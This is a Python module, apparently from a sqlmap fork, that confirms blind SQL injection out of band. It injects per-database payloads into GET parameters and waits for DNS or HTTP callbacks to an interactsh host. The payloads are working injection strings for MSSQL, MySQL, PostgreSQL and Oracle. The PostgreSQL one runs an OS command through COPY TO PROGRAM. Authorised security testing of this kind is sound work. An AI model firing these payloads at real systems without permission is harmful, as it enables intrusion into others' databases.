#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission

Out-of-band (OAST) SQL injection confirmation for host-scan.

Time-based blind checks are the last line of defence for a fully-blind injection point, but
on a jittery / high-latency target they both miss real bugs and mis-flag noise. This module
adds an orthogonal, high-signal confirmation channel: it injects per-DBMS payloads that make
the database itself perform a DNS/HTTP callback to an interactsh domain we control. A single
captured interaction is near-zero-false-positive proof that our input reached, and was
executed by, the back-end SQL engine - regardless of how the page renders or how noisy its
response timing is.

It is strictly opt-in ('--oob-sqli') and strictly best-effort. It reuses the fork's own
interactsh client (lib/request/interactsh) and the host-scan request stack
(lib/scanner/discovery._get). If the crypto dependency is missing, no interaction server is
reachable, or nothing ever calls back, every entry point degrades cleanly to None/False/[] -
it never raises into the caller.

Scope: this module tests ONE GET query-string parameter per call (testUrl) and iterates GET,
parametrized targets in testTargets. POST bodies, headers, cookies and other injection places
are intentionally OUT OF SCOPE here - they are covered by sqlmap's normal engine once
host-scan hands its findings to it.
"""

from lib.core.data import logger
from thirdparty import six
from thirdparty.six.moves import urllib as _urllib

# The OOB tier rides entirely on the fork's interactsh client. Import defensively so this
# module can always be imported (available() then simply reports False) even in a stripped
# environment where the request layer is unavailable.
try:
    from lib.request import interactsh
except Exception:
    interactsh = None

# Optional pretty exception rendering; degrade to str() if unavailable.
try:
    from lib.core.common import getSafeExString as _getSafeExString
except Exception:
    _getSafeExString = None


# Per-DBMS OOB vectors. Each template appends to the parameter's original value (%(VAL)s)
# and embeds the callback HOST (%(OOB)s, a DNS name under our interactsh correlation id), so
# a successful injection triggers a DNS/HTTP lookup we capture. These are confirmation
# payloads, not exploitation - they only cause a name resolution. Ordered set:
OOB_PAYLOADS = (
    ("Microsoft SQL Server", "%(VAL)s;DECLARE @q VARCHAR(1024);SET @q='\\\\\\\\%(OOB)s\\\\x';EXEC master..xp_dirtree @q;--"),
    ("MySQL", "%(VAL)s AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\%(OOB)s\\\\x')))-- -"),
    ("PostgreSQL", "%(VAL)s;COPY (SELECT '') TO PROGRAM 'nslookup %(OOB)s';-- -"),
    ("Oracle", "%(VAL)s AND (SELECT UTL_INADDR.GET_HOST_ADDRESS('%(OOB)s') FROM DUAL) IS NOT NULL-- -"),
)

# Poll budget after firing an endpoint's payloads (attempts * delay = worst-case wait).
_POLL_ATTEMPTS = 6
_POLL_DELAY = 2

# Common DBMS-name aliases so a short/loose hint (e.g. "mssql", "postgres") still selects the
# right vector; keys are the canonical names used in OOB_PAYLOADS.
_DBMS_ALIASES = {
    "microsoft sql server": ("mssql", "ms sql", "sql server", "sqlserver", "microsoft", "sql-server"),
    "mysql": ("mysql", "mariadb", "maria"),
    "postgresql": ("postgresql", "postgres", "postgre", "pgsql", "psql"),
    "oracle": ("oracle", "ora", "oci"),
}


def _safe(ex):
    """Best-effort, never-raising rendering of an exception for a debug log line."""

    try:
        if _getSafeExString is not None:
            return _getSafeExString(ex)
    except Exception:
        pass
    try:
        return str(ex)
    except Exception:
        return "unknown error"


def available():
    """True only when the crypto needed to talk to an interactsh server is present.

    Registration (which needs a reachable server) is attempted lazily in testUrl, so this only
    gates on the hard dependency; a True here does NOT guarantee a working callback channel."""

    try:
        return bool(interactsh is not None and interactsh.hasCrypto())
    except Exception:
        return False


def _queryParams(url):
    """Return the URL's query parameters as a list of decoded (name, value) tuples."""

    try:
        query = _urllib.parse.urlparse(url).query
        return _urllib.parse.parse_qsl(query, keep_blank_values=True)
    except Exception:
        return []


def _setParam(url, parameter, newValue):
    """Return `url` with `parameter`'s query value replaced by `newValue` (all other params
    preserved, value URL-encoded). Appends the parameter if it is not already present.
    Returns None on any parse failure."""

    try:
        parsed = _urllib.parse.urlparse(url)
        pairs = _urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        rebuilt = []
        found = False
        for name, value in pairs:
            if name == parameter:
                rebuilt.append((name, newValue))
                found = True
            else:
                rebuilt.append((name, value))
        if not found:
            rebuilt.append((parameter, newValue))
        newQuery = _urllib.parse.urlencode(rebuilt)
        return _urllib.parse.urlunparse(parsed._replace(query=newQuery))
    except Exception as ex:
        logger.debug("oob-sqli: could not build payload URL for '%s' (%s)" % (url, _safe(ex)))
        return None


def _dbmsMatches(dbms, hint):
    """Loose, case-insensitive match of a canonical DBMS name against a user/engine hint."""

    try:
        d = (dbms or "").lower()
        h = (hint or "").lower().strip()
        if not h:
            return False
        if h in d or d in h:
            return True
        for alias in _DBMS_ALIASES.get(d, ()):
            if alias in h or h in alias:
                return True
    except Exception:
        pass
    return False


def _selectPayloads(dbmsHint):
    """Pick the payload subset to fire: just the hinted DBMS's vector when a usable hint is
    given (falling back to the full set if it matches nothing), otherwise all vectors."""

    if not dbmsHint:
        return list(OOB_PAYLOADS)
    selected = [(dbms, tpl) for (dbms, tpl) in OOB_PAYLOADS if _dbmsMatches(dbms, dbmsHint)]
    return selected or list(OOB_PAYLOADS)


def _interactionHit(interaction, correlationId):
    """True if any string field of a decrypted interaction record carries our correlation id
    (interactsh already keys polling by it; this is a belt-and-suspenders confirmation that a
    returned record - full-id / host / raw request - really is ours)."""

    try:
        if not correlationId or not hasattr(interaction, "values"):
            return False
        for value in interaction.values():
            try:
                if isinstance(value, six.string_types) and correlationId in value:
                    return True
            except Exception:
                continue
    except Exception:
        pass
    return False


def testUrl(url, parameter, value="1", dbmsHint=None):
    """Fire OOB SQLi confirmation payloads at a single GET query-string parameter.

    Registers a throwaway interactsh callback, injects one payload per candidate DBMS (only the
    hinted one when `dbmsHint` is given) with `parameter` set to <original value><payload>, then
    polls the interaction server. Returns a confirmation dict on the first captured callback,
    else None. Never raises; returns None whenever OOB is unavailable (no crypto, no server
    registration, or no callback within the poll budget).

    On confirmation returns:
        {"confirmed": True,
         "dbms": <attributed DBMS, or "unknown (OOB)" when several vectors were fired>,
         "parameter": parameter,
         "url": url,
         "oobDomain": <callback DNS suffix>}
    """

    if not available():
        return None

    if not url or not parameter:
        return None

    interact = None
    try:
        interact = interactsh.Interactsh()
        if not interact.registered:
            logger.debug("oob-sqli: no interactsh server registered; skipping OOB test for '%s'" % url)
            return None

        oobHost = interact.dnsDomain()
        payloads = _selectPayloads(dbmsHint)

        # Attribute the finding to a specific DBMS only when a single vector was fired;
        # otherwise a callback could have come from any of them.
        singleDbms = payloads[0][0] if len(payloads) == 1 else None

        # Import lazily: keeps this module importable early and avoids pulling in the request
        # stack until an OOB test is actually run.
        from lib.scanner import discovery

        for dbms, template in payloads:
            try:
                payloadValue = template % {"VAL": value if value is not None else "", "OOB": oobHost}
            except Exception as ex:
                logger.debug("oob-sqli: payload build failed for %s (%s)" % (dbms, _safe(ex)))
                continue

            craftedUrl = _setParam(url, parameter, payloadValue)
            if not craftedUrl:
                continue

            try:
                discovery._get(craftedUrl)
            except Exception as ex:
                logger.debug("oob-sqli: request failed for '%s' (%s)" % (url, _safe(ex)))

        interactions = interact.pollUntil(attempts=_POLL_ATTEMPTS, delay=_POLL_DELAY)
        for interaction in interactions or []:
            if _interactionHit(interaction, interact.correlationId):
                dbms = singleDbms or "unknown (OOB)"
                logger.info("oob-sqli: out-of-band callback confirms SQL injection on parameter '%s' (%s)" % (parameter, url))
                return {
                    "confirmed": True,
                    "dbms": dbms,
                    "parameter": parameter,
                    "url": url,
                    "oobDomain": oobHost,
                }

        return None
    except Exception as ex:
        logger.debug("oob-sqli: OOB test errored for '%s' (%s)" % (url, _safe(ex)))
        return None
    finally:
        if interact is not None:
            try:
                interact.close()
            except Exception:
                pass


def testTargets(targets, guard=None, maxTargets=25):
    """Run testUrl across host-scan kb.targets-style tuples.

    Each target is a (url, method, data, cookie, headers) tuple. Only GET requests that carry
    query-string parameters are considered; every other target (non-GET or paramless) is
    skipped. Each distinct parameter of a qualifying URL is tested, and testing stops once
    `maxTargets` total parameter tests have been performed. When a `guard` (lib/scanner/scope
    ScopeGuard) is supplied, out-of-scope URLs are skipped. Returns the list of confirmation
    dicts from testUrl. Fully defensive: returns [] on any error and never raises.
    """

    confirmed = []
    try:
        if not available() or not targets:
            return confirmed

        tested = 0
        for target in targets:
            if tested >= maxTargets:
                break

            try:
                url = target[0]
                method = target[1] if len(target) > 1 else "GET"
            except Exception:
                continue

            if not url:
                continue
            if method and str(method).upper() != "GET":
                continue

            if guard is not None:
                try:
                    if not guard.inScope(url):
                        continue
                except Exception:
                    pass

            params = _queryParams(url)
            if not params:
                continue

            seen = set()
            for name, value in params:
                if tested >= maxTargets:
                    break
                if not name or name in seen:
                    continue
                seen.add(name)
                tested += 1
                try:
                    result = testUrl(url, name, value=value if value else "1")
                except Exception as ex:
                    logger.debug("oob-sqli: testUrl errored for '%s' param '%s' (%s)" % (url, name, _safe(ex)))
                    result = None
                if result:
                    confirmed.append(result)
    except Exception as ex:
        logger.debug("oob-sqli: testTargets errored (%s)" % _safe(ex))

    return confirmed
